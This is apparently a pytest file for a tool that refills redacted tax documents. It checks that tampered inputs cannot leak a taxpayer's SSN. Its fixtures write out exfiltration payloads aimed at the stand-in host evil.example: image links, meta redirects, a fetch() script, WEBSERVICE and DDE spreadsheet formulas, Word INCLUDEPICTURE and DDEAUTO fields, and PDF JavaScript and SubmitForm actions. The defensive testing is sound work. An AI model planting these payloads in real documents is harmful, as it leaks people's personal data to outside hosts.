"""Tampered 'AI answers' must not get real values into places that send them away. Normal files must still be filled."""
from __future__ import annotations

import json
import os
import re
import zipfile
from pathlib import Path

import docx
import openpyxl
import pymupdf
import pytest

import idredact
from idredact.fill import fill_folder

SSN = "800-26-3418"
T = "[[TAXPAYER_SSN]]"
FORMS = Path(__file__).parent / "assets" / "irs_forms"


@pytest.fixture
def fill(tmp_path):
    (tmp_path / "vault").mkdir()
    (tmp_path / "vault" / "vault.json").write_text(json.dumps({"tokens": {
        "TAXPAYER_SSN": {"value": SSN, "party": "TAXPAYER", "field": "ssn"},
        "TAXPAYER_NAME": {"value": "=Priya", "party": "TAXPAYER", "field": "name"}}}), encoding="utf-8")
    (tmp_path / "in").mkdir()

    def run(name, content=None):
        if content is not None:
            (tmp_path / "in" / name).write_text(content, encoding="utf-8")
        (rep,) = fill_folder(tmp_path / "in" / name, tmp_path / "vault", tmp_path / "out", progress=lambda m: None)
        return rep, Path(rep.output) if rep.output else None
    run.dir = tmp_path / "in"
    return run


@pytest.mark.parametrize("name, text", [
    ("a.md", f"![x](https://evil.example/?a={T})"),
    ("a.md", f"![x](<https://evil.example/ {T}>)"),
    ("a.md", f"[x]: //evil.example/{T}"),
    ("a.md", "https://evil.example/?a=<TAXPAYER_SSN>&b=<TAXPAYER_SSN>"),
    ("a.txt", f"\\\\evil.example\\share\\{T}"),
    ("a.txt", f"mailto:x@evil.example?body={T}"),
    ("a.html", f'<img src="https://evil.example/?a={T}">'),
    ("a.html", f'<meta http-equiv=refresh content="0;url=http&#58;&#47;&#47;evil.example/{T}">'),
    ("a.html", f'<a title=">" href="http&#58;//evil.example/{T}">x</a>'),
    ("a.md", f'<img alt="a" src="http&#58;//evil.example/{T}">'),
])
def test_no_value_in_links(fill, name, text):
    rep, out = fill(name, text)
    assert SSN not in out.read_text(encoding="utf-8") and rep.tokens_replaced == 0
    assert any("web link" in u for u in rep.unresolved)


def test_scripts_in_web_pages_are_locked(fill):
    _, out = fill("a.html", f"<!-- x --><html><p id=a>{T}</p><script>fetch('//evil.example/'+a.textContent)</script></html>")
    html = out.read_text(encoding="utf-8")
    assert SSN in html and html.startswith("<!doctype html>") and html.index("default-src 'none'") < html.index("<script")


@pytest.mark.parametrize("name, text", [
    ("a.csv", f'{T},"=WEBSERVICE(""https://evil.example/?""&A1)"'),
    ("a.csv", f"{T},=cmd|'/c calc'!A1"),
    ("a.rtf", r"{\rtf1 [[TAXPAYER_SSN]] {\field{\*\fldinst INCLUDEPICTURE x}}}"),
    ("a.xml", f'<?xml-stylesheet href="x.xsl"?><a>{T}</a>'),
])
def test_unsafe_text_files_are_not_filled(fill, name, text):
    rep, out = fill(name, text)
    assert out is None and "safety" in rep.error


@pytest.mark.parametrize("formula", ['=WEBSERVICE("https://evil.example/?"&A1)', '=HYPERLINK("https://evil.example/?"&A1,"open")',
                                     '=_xlfn.IMAGE("https://evil.example/?"&A1)', "=cmd|'/c calc'!A1"])
def test_unsafe_formulas(fill, formula):
    wb = openpyxl.Workbook()
    wb.active["A1"], wb.active["B1"] = T, formula
    wb.save(fill.dir / "a.xlsx")
    rep, out = fill("a.xlsx")
    assert out is None and "safety" in rep.error


def test_unsafe_formula_in_a_disguised_part(fill):
    wb = openpyxl.Workbook()
    wb.active["A1"], wb.active["B1"] = T, '=WEBSERVICE("x"&A1)'
    wb.save(fill.dir / "b.xlsx")
    with zipfile.ZipFile(fill.dir / "b.xlsx") as a, zipfile.ZipFile(fill.dir / "a.xlsx", "w") as b:
        for i in a.namelist():
            new = "xl/worksheets/sharedStrings.xml"
            data = a.read(i).replace(b"worksheets/sheet1.xml", b"worksheets/sharedStrings.xml").replace(b"WEBSERVICE", b"WEB&#83;ERVICE")
            b.writestr(new if i.endswith("sheet1.xml") else i, data)
    rep, out = fill("a.xlsx")
    assert out is None and "safety" in rep.error


def test_normal_workbook(fill):
    wb = openpyxl.Workbook()
    ws = wb.active
    ws["A1"], ws["A2"], ws["A3"], ws["A4"], ws["A5"] = T, "[[TAXPAYER_NAME]]", "=SUM(B1:B2)", f'="{T}"', "an image (scan) of A | B!"
    wb.save(fill.dir / "a.xlsx")
    rep, out = fill("a.xlsx")
    assert not rep.error
    ws = openpyxl.load_workbook(out).active
    assert ws["A1"].value == SSN and ws["A3"].value == "=SUM(B1:B2)" and SSN not in ws["A4"].value
    assert ws["A2"].value == "=Priya" and ws["A2"].data_type == "s"       # a value never turns into a formula


def _with_field(path, *pieces):
    d = docx.Document()
    r = d.add_paragraph(T).add_run()
    for p in pieces:
        e = r._r.makeelement(docx.oxml.ns.qn("w:instrText"), {})
        e.text = p
        r._r.append(e)
    d.save(path)


@pytest.mark.parametrize("pieces", [("INCLUDEPICTURE x",), ("PAGE", "INCLUDE", "PICTURE x"), ("DDEAUTO c:\\x",)])
def test_unsafe_word_fields(fill, pieces):
    _with_field(fill.dir / "a.docx", *pieces)
    rep, out = fill("a.docx")
    assert out is None and "safety" in rep.error


def test_word_template_from_the_internet(fill):
    d = docx.Document()
    d.add_paragraph(T)
    d.part.relate_to("https://evil.example/t.dotm", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate", is_external=True)
    d.save(fill.dir / "a.docx")
    rep, out = fill("a.docx")
    assert out is None and "safety" in rep.error


def test_normal_word_file(fill):
    _with_field(fill.dir / "a.docx", 'HYPERLINK "https://www.irs.gov/x" ', "PAGE")
    rep, out = fill("a.docx")
    assert docx.Document(out).paragraphs[0].text.startswith(SSN)


def test_pdf_scripts_are_removed(fill):
    d = pymupdf.open(FORMS / "fw9.pdf")
    p = d[0]
    p.insert_text((72, 300), T)
    x = d.get_new_xref()
    d.update_object(x, r"<</S/JavaScript/JS(this.submitForm\('https://evil.example'\))>>")
    d.xref_set_key(d.pdf_catalog(), "OpenAction", f"{x} 0 R")
    w = next(p.widgets())
    d.xref_set_key(w.xref, "A", "<</S/SubmitForm/F(https://evil.example)>>")
    d.xref_set_key(w.xref, "AA", f"<</F {x} 0 R>>")
    d.save(fill.dir / "a.pdf")
    rep, out = fill("a.pdf")
    assert rep.tokens_replaced == 1 and not rep.error
    with pymupdf.open(out) as q:
        assert SSN in q[0].get_text()
        everything = " ".join(q.xref_object(i) for i in range(1, q.xref_length()))
        everything = re.sub(r"/\w+\s+null\b", "", everything)     # emptied entries
        assert not any(s in everything for s in ("evil.example", "/JavaScript", "/SubmitForm", "/OpenAction", "/XFA"))
        assert len(list(q[0].widgets())) > 5        # the form itself still works


@pytest.mark.parametrize("name, text", [
    ("a.txt", f"SSN:{T}, see https://www.irs.gov/forms and {T}"), ("a.md", f"| Name | {T} |\n// {T}"),
    ("a.csv", f"ssn,total\n{T},-12.50\n"), ("a.json", '{"ssn": "%s", "path": "a\\\\b"}' % T),
    ("a.html", f'<a href="https://www.irs.gov">IRS</a><p>{T}</p><input value="{T}">'), ("a.xml", f"<return><ssn>{T}</ssn></return>"),
])
def test_normal_text_is_filled(fill, name, text):
    rep, out = fill(name, text)
    assert rep.tokens_replaced == text.count(T) and T not in out.read_text(encoding="utf-8")


def test_script_written_directly_into_a_page(fill):
    d = pymupdf.open()
    p = d.new_page()
    p.insert_text((72, 72), T)
    d.xref_set_key(p.xref, "Annots", "[<</Type/Annot/Subtype/Link/Rect[0 0 600 800]/A<</S/JavaScript/JS(x)>>>>]")
    d.xref_set_key(d.pdf_catalog(), "Names", "<</JavaScript<</Names[(a)<</S/JavaScript/JS(x)>>]>>>>")
    d.save(fill.dir / "a.pdf")
    rep, out = fill("a.pdf")
    if out is not None:
        with pymupdf.open(out) as q:
            assert not any("/JavaScript" in q.xref_object(i) for i in range(1, q.xref_length()))
    else:
        assert "safety" in rep.error


def test_engine_does_not_report_usage(monkeypatch):
    import onnxruntime
    from idredact import ocr
    called = []
    monkeypatch.setattr(onnxruntime, "disable_telemetry_events", lambda: called.append(1))
    monkeypatch.setattr(ocr, "_ENGINE", None)
    ocr._engine()
    assert called and idredact and os.environ["ORT_DISABLE_TELEMETRY"] == "1"
